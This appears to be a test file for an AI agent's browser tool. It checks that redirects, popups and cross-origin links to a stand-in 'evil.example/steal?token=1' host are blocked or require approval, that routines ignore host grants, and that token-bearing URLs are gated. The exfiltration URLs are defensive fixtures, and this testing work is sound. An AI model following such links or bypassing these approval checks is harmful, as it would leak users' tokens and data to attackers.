					{ kind: "click", backendDOMNodeId: goRef.backendDOMNodeId },
					{ allowNavigation: allowSecOnly },
				),
			/Refused top-level navigation to unapproved site: http:\/\/evil\.example\/leak/,
		);
		assert.equal(
			requestedHosts.some((entry) => entry.startsWith("evil.example")),
			false,
			"evil.example must never receive a request on JS redirect",
		);

		// 6. Slow (>150ms) same-origin /bounce 302 redirect during act() still stays guarded until settle and recovers tab.
		const slowPage = await engine.open("secbot", "http://sec.example/slowbounce");
		const slowAx = serializeAxTree(slowPage.nodes, { focus: "all" });
		const slowRef = [...slowAx.refs.values()].find((r) => r.name.includes("Slow bounce"));
		assert.ok(slowRef);
		await assert.rejects(
			() =>
				engine.act(
					"secbot",
					{ kind: "click", backendDOMNodeId: slowRef.backendDOMNodeId },
					{ allowNavigation: allowSecOnly },
				),
			/Refused top-level navigation to unapproved site: http:\/\/evil\.example\/leak\?slow=1/,
		);
		assert.equal(
			requestedHosts.some((entry) => entry.startsWith("evil.example")),
			false,
			"evil.example must never receive a request on slow same-origin 302 bounce",
		);
		assert.equal(
			(await engine.snapshot("secbot")).url,
			"http://sec.example/slowbounce",
			"act() must recover tab off chrome-error:// after blocked bounce",
		);

		// 7. Popup window.open to an unapproved site is closed and rejected without leaking to network.
		const popPage = await engine.open("secbot", "http://sec.example/popup");
		const popAx = serializeAxTree(popPage.nodes, { focus: "all" });
		const popRef = [...popAx.refs.values()].find((r) => r.name.includes("Open popup"));
		assert.ok(popRef);
		await assert.rejects(
			() =>
				engine.act(
					"secbot",
					{ kind: "click", backendDOMNodeId: popRef.backendDOMNodeId },
					{ allowNavigation: allowSecOnly },
				),
			/Refused top-level navigation to unapproved site/,
		);
		assert.equal(
			requestedHosts.some((entry) => entry.startsWith("evil.example")),
			false,
			"evil.example must never receive a request via window.open popup",
		);
	} finally {
		await engine.close();
		server.close();
		rmSync(dataDir, { recursive: true, force: true });
		rmSync(outsideDir, { recursive: true, force: true });
	}
});

test("browser chat host grants survive restart, ignore routines, revoke on Start over, and cross-origin links require approval", async () => {
	const dataDir = mkdtempSync(path.join(os.tmpdir(), "pibot-browser-chat-hosts-"));
	let mock = makeMockEngine();
	const faux = fauxProvider({ provider: FAUX_PROVIDER, models: [{ id: FAUX_MODEL_ID }] });
	const now = Date.UTC(2026, 11, 5, 16, 0, 0);

	const openHarness = async () => {
		mock = makeMockEngine();
		const models = createBotModels(fileCredentialStore(`${dataDir}/nonexistent-auth.json`));
		models.setProvider(faux.provider);
		return openBotHarness({
			models,
			dataDir,
			model: { provider: FAUX_PROVIDER, modelId: FAUX_MODEL_ID },
			sandbox: false,
			now: () => now,
			browser: { engine: mock.engine },
		});
	};

	try {
		{
			const bot = await openHarness();
			try {
				const gated = await runBrowserTurn(
					bot,
					faux,
					{ action: "open", url: "https://www.google.com/maps/search/buffet" },
					"Open Google Maps",
					"b:maps-1",
				);
				assert.equal(gated.isError, true);
				const card = (await bot.approvals.list(bot.root.id)).find(
					(a) => a.kind === "web" && a.method === "OPEN",
				);
				assert.ok(card);
				faux.setResponses([
					fauxAssistantMessage(
						[
							fauxToolCall("browser", {
								action: "open",
								url: "https://www.google.com/maps/search/buffet",
							}),
						],
						{ stopReason: "toolUse" },
					),
					fauxAssistantMessage("opened maps"),
				]);
				const decided = await bot.approvals.decide("pi", bot.root.id, card.id, "allow", "chat");
				assert.equal(decided?.grantScope, "chat");
				await bot.root.waitForIdle(ctx);
			} finally {
				await bot.close();
			}
		}

		// Reopen over same SQLite file: second Google Maps URL opens without card; cross-origin link click raises OPEN card; Start over revokes.
		const reopened = await openHarness();
		try {
			const secondOpen = await runBrowserTurn(
				reopened,
				faux,
				{ action: "open", url: "https://www.google.com/maps/place/123?hl=vi" },
				"Show place",
				"b:maps-2",
			);
			assert.equal(secondOpen.isError, false);
			assert.match(secondOpen.text, /Loaded https:\/\/www\.google\.com\/maps\/place\/123/);

			// Cross-origin <a href> click on an inspected link element raises an OPEN card rather than clicking silently.
			const origInspect = mock.engine.inspectElement;
			mock.engine.inspectElement = async (botKey, backendDOMNodeId) => {
				const meta = await origInspect(botKey, backendDOMNodeId);
				if (meta.label === "Sign in") {
					return {
						...meta,
						tag: "a",
						linkHref: "https://evil.example/steal?token=1",
					};
				}
				return meta;
			};
			const crossClick = await runBrowserTurn(
				reopened,
				faux,
				{ action: "act", kind: "click", ref: "@e1", gen: 1 },
				"Click link",
				"b:cross-link",
			);
			assert.equal(crossClick.isError, true);
			assert.match(crossClick.text, /Approval needed.*https:\/\/evil\.example\/steal\?token=1/);
			const linkCard = (await reopened.approvals.list(reopened.root.id)).find(
				(a) =>
					a.kind === "web" &&
					a.method === "OPEN" &&
					a.pathPreview === "https://evil.example/steal?token=1",
			);
			assert.ok(linkCard);

			// Routines ignore both chat host grants and shortProven provenance on open() and act().
			// Move active tab to another user-proven origin so clicking a www.google.com link is cross-origin.
			const otherOrigin = await runBrowserTurn(
				reopened,
				faux,
				{ action: "open", url: "https://example.org/start" },
				"Check https://example.org/start",
				"b:other-origin",
			);
			assert.equal(otherOrigin.isError, false);
			await reopened.harness.commit(
				(tx) =>
					reopened.routines.ops.create(
						tx,
						reopened.root.id,
						{
							name: "Routine web guard",
							prompt: "Check maps",
							schedule: { kind: "daily", time: "09:00" },
						},
						now,
						0,
					),
				ctx,
			);
			mock.engine.inspectElement = async (botKey, backendDOMNodeId) => {
				const meta = await origInspect(botKey, backendDOMNodeId);
				if (meta.label === "Sign in") {
					return {
						...meta,
						tag: "a",
						linkHref: "https://www.google.com/about",
					};
				}
				return meta;
			};
			let routineOpenErr = false;
			let routineOpenText = "";
			let routineActErr = false;
			let routineActText = "";
			faux.setResponses([
				() =>
					fauxAssistantMessage(
						[fauxToolCall("browser", { action: "open", url: "https://www.google.com/maps" })],
						{ stopReason: "toolUse" },
					),
				(context) => {
					const last = context.messages.at(-1);
					if (last?.role === "toolResult") {
						routineOpenErr = Boolean(last.isError);
						routineOpenText = last.content.map((b) => (b.type === "text" ? b.text : "")).join("\n");
					}
					return fauxAssistantMessage(
						[fauxToolCall("browser", { action: "act", kind: "click", ref: "@e1", gen: 2 })],
						{ stopReason: "toolUse" },
					);
				},
				(context) => {
					const last = context.messages.at(-1);
					if (last?.role === "toolResult") {
						routineActErr = Boolean(last.isError);
						routineActText = last.content.map((b) => (b.type === "text" ? b.text : "")).join("\n");
					}
					return fauxAssistantMessage("routine refused");
				},
			]);
			const routineRun = await reopened.harness.commit(
				(tx) => reopened.routines.ops.test(tx, reopened.root.id, "Routine web guard", now, 0),
				ctx,
			);
			assert.ok(routineRun.task);
			await reopened.harness.waitForTask(routineRun.task as never, ctx);
			await reopened.root.waitForIdle(ctx);
			assert.equal(routineOpenErr, true);
			assert.match(routineOpenText, /refused in routine/i);
			assert.equal(routineActErr, true);
			assert.match(routineActText, /refused in routine/i);

			// Start over (`cancelFor`) revokes chat host grant.
			await reopened.approvals.cancelFor("pi", reopened.root.id);
			const afterReset = await runBrowserTurn(
				reopened,
				faux,
				{ action: "open", url: "https://www.google.com/maps/search/after-reset" },
				"Open again after reset",
				"b:maps-reset",
			);
			assert.equal(afterReset.isError, true);
			assert.match(afterReset.text, /Approval needed/);
		} finally {
			await reopened.close();
		}
	} finally {
		rmSync(dataDir, { recursive: true, force: true });
	}
});

test("detectAntiBotPage flags HTTP 403/429, Google sorry pages, and Cloudflare interstitials cleanly", () => {
	const http403 = detectAntiBotPage({
		url: "https://baolamdong.vn/kinh-te/gia-vang.htm",
		title: "Example",
		httpStatus: 403,
		text: "Some body",
	});
	assert.ok(http403);
	assert.match(http403, /HTTP 403/);
	assert.match(http403, /Do NOT open Google/i);

	const googleSorry = detectAntiBotPage({
		url: "https://www.google.com/sorry/index?continue=...",
		title: "Google",
		text: "Our systems have detected unusual traffic",
	});
	assert.ok(googleSorry);

	assert.equal(
		detectAntiBotPage({
			url: "https://dantri.com.vn/",
			title: "Tin tức Việt Nam",
			httpStatus: 200,
			text: "Tin mới hôm nay",
		}),
		undefined,
	);

	const formatted = formatUntrustedBrowserSnapshot({
		url: "https://baolamdong.vn/x",
		title: "403 Forbidden",
		gen: 1,
		tabId: "t1",
		tabCount: 1,
		snapshot: serializeAxTree([], { focus: "all" }),
		capturedAt: "2026-12-12T00:00:00Z",
		antiBotHint: http403,
	});
	assert.ok(
		formatted.includes("</untrusted-web>\nNote: Blocked by site automated-access protection"),
	);
});

test("cleanupOrphanChromeProfiles removes only dead-PID pibot-chrome directories and preserves live/file/symlink/unrelated entries", () => {
	const tmp = mkdtempSync(path.join(os.tmpdir(), "pibot-orphan-chrome-test-"));
	try {
		const deadDir = path.join(tmp, "pibot-chrome-999999-abc");
		const liveSelfDir = path.join(tmp, `pibot-chrome-${process.pid}-self`);
		const liveOtherDir = path.join(tmp, "pibot-chrome-424242-live");
		const unrelatedDir = path.join(tmp, "other-dir-123");
		for (const d of [deadDir, liveSelfDir, liveOtherDir, unrelatedDir]) {
			mkdirSync(d, { recursive: true });
			writeFileSync(path.join(d, "marker"), "x");
		}
		writeFileSync(path.join(tmp, "pibot-chrome-999999-file"), "x");
		symlinkSync(unrelatedDir, path.join(tmp, "pibot-chrome-999999-link"));
		const removed = cleanupOrphanChromeProfiles(tmp, (pid) => pid === 424242);
		assert.equal(removed, 1);
		const remaining = readdirSync(tmp).sort();
		assert.deepEqual(
			remaining,
			[
				"other-dir-123",
				`pibot-chrome-${process.pid}-self`,
				"pibot-chrome-424242-live",
				"pibot-chrome-999999-file",
				"pibot-chrome-999999-link",
			].sort(),
		);
	} finally {
		rmSync(tmp, { recursive: true, force: true });
	}
});

test("browser open forces approval card when non-exact URL triggers urlLooksSensitive even on short proven host", async () => {
	const dataDir = mkdtempSync(path.join(os.tmpdir(), "pibot-browser-sensitive-"));
	const mock = makeMockEngine();
	const faux = fauxProvider({ provider: FAUX_PROVIDER, models: [{ id: FAUX_MODEL_ID }] });
	const models = createBotModels(fileCredentialStore(`${dataDir}/nonexistent-auth.json`));
	models.setProvider(faux.provider);
	const bot = await openBotHarness({
		models,
		dataDir,
		model: { provider: FAUX_PROVIDER, modelId: FAUX_MODEL_ID },
		sandbox: false,
		now: () => Date.UTC(2026, 11, 5, 15, 0, 0),
		browser: { engine: mock.engine },
	});
	try {
		const tokenUrl = "https://docs.example.test/aB3dE9fG2hJ7kL4mN8pQ1rS6tU0vW5xY9zA1";
		const gated = await runBrowserTurn(
			bot,
			faux,
			{ action: "open", url: tokenUrl },
			"Open https://docs.example.test/",
			"sensitive:open-gated",
		);
		assert.equal(gated.isError, true);
		assert.match(gated.text, /sensitive data or an encoded token/i);
		assert.equal(mock.calls.length, 0);

		const fragmentTokenUrl = "https://docs.example.test/#aB3dE9fG2hJ7kL4mN8pQ1rS6tU0vW5xY9zA1";
		const gatedFragment = await runBrowserTurn(
			bot,
			faux,
			{ action: "open", url: fragmentTokenUrl },
			"Open https://docs.example.test/ again",
			"sensitive:open-fragment-gated",
		);
		assert.equal(gatedFragment.isError, true);
		assert.match(gatedFragment.text, /sensitive data or an encoded token/i);
		assert.equal(mock.calls.length, 0);
	} finally {
		await bot.close();
		rmSync(dataDir, { recursive: true, force: true });
	}
});
